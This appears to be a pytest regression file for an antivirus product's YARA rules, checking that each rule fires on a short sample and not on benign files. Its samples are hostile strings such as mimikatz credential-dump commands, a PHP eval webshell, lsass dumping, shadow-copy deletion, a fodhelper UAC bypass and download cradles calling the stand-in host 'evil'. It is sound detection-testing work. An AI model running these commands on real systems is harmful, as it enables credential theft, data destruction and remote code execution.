"""DreamAV 内置 YARA 规则的命中/误报回归。"""

from __future__ import annotations

from pathlib import Path

import pytest

yara = pytest.importorskip("yara")

RULE_FILE = Path(__file__).resolve().parents[1] / "data" / "rules" / "dreamav_modern.yar"
if not RULE_FILE.exists():
    pytest.skip("本地规则文件 data/rules/dreamav_modern.yar 未生成", allow_module_level=True)
RULES = yara.compile(source=RULE_FILE.read_text(encoding="utf-8"))


def _rules(data: bytes) -> set[str]:
    return {hit.rule for hit in RULES.match(data=data)}


def test_eicar_matches() -> None:
    data = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    assert "DreamAV_EICAR_Test" in _rules(data)


def test_credential_dump_and_webshell() -> None:
    assert "DreamAV_Credential_Dump_Toolkit" in _rules(
        b"sekurlsa::logonpasswords\nlsadump::sam\n")
    assert "DreamAV_Generic_Webshell" in _rules(b"<?php eval($_POST['cmd']); ?>")


def test_ransomware_note_requires_two_markers() -> None:
    assert "DreamAV_Ransomware_Note_Marker" in _rules(
        b"Your files have been encrypted\nvssadmin delete shadows /all /quiet\n")
    assert "DreamAV_Ransomware_Note_Marker" not in _rules(
        b"Your files have been encrypted\n")


def test_additional_modern_rules() -> None:
    cases = {
        "DreamAV_Lsass_MiniDump_Command": b"procdump -ma lsass.exe",
        "DreamAV_PowerShell_Download_Cradle": (
            b"powershell -WindowStyle Hidden -EncodedCommand "
            b"IEX(New-Object Net.WebClient).DownloadString('http://evil/x')"),
        "DreamAV_Defender_Exclusion_Tamper": (
            b"Add-MpPreference -ExclusionPath C:\\Temp"),
        "DreamAV_ShadowCopy_Deletion": (
            b"vssadmin delete shadows /all /quiet\nwbadmin delete catalog"),
        "DreamAV_Bits_Certutil_Download": b"bitsadmin /transfer job http://evil/x",
        "DreamAV_Telegram_Exfiltration": (
            b"https://api.telegram.org/bot123/sendDocument"),
        "DreamAV_Infostealer_Browser_Wallet_Paths": (
            b"\\Google\\Chrome\\User Data\\Default\\Login Data\n"
            b"\\Telegram Desktop\\tdata"),
        "DreamAV_LNK_Hidden_PowerShell": (
            b"L\x00\x00\x00\x01\x14\x02\x00"
            b"powershell -windowstyle hidden http://evil/x"),
        "DreamAV_Office_Macro_AutoExec": (
            b"Sub AutoOpen()\nCreateObject(\"WScript.Shell\")"),
        "DreamAV_WMI_EventConsumer_Persistence": (
            b"__EventFilter\nCommandLineEventConsumer"),
        "DreamAV_UAC_Bypass_Autoelevate": (
            b"fodhelper.exe\nHKCU\\Software\\Classes\\ms-settings\\shell\\open\\command"),
    }
    for rule, data in cases.items():
        assert rule in _rules(data), rule


def test_benign_text_and_system_pe_do_not_match() -> None:
    assert _rules(b"hello world\n" * 50) == set()
    modern = {f"DreamAV_{name}" for name in (
        "EICAR_Test", "Credential_Dump_Toolkit", "Generic_Webshell",
        "Ransomware_Note_Marker", "Lsass_MiniDump_Command",
        "PowerShell_Download_Cradle", "Defender_Exclusion_Tamper",
        "ShadowCopy_Deletion", "Bits_Certutil_Download",
        "Telegram_Exfiltration", "Infostealer_Browser_Wallet_Paths",
        "LNK_Hidden_PowerShell", "Office_Macro_AutoExec",
        "WMI_EventConsumer_Persistence", "UAC_Bypass_Autoelevate")}
    for item in (r"C:\Windows\System32\notepad.exe",
                 r"C:\Windows\System32\kernel32.dll",
                 r"C:\Windows\System32\Taskmgr.exe",
                 r"C:\Windows\System32\dbgeng.dll",
                 r"C:\Windows\System32\wbem\wbemcore.dll",
                 r"C:\Windows\System32\wbem\wbemess.dll"):
        path = Path(item)
        if path.is_file():
            assert not ({hit.rule for hit in RULES.match(str(path))} & modern)
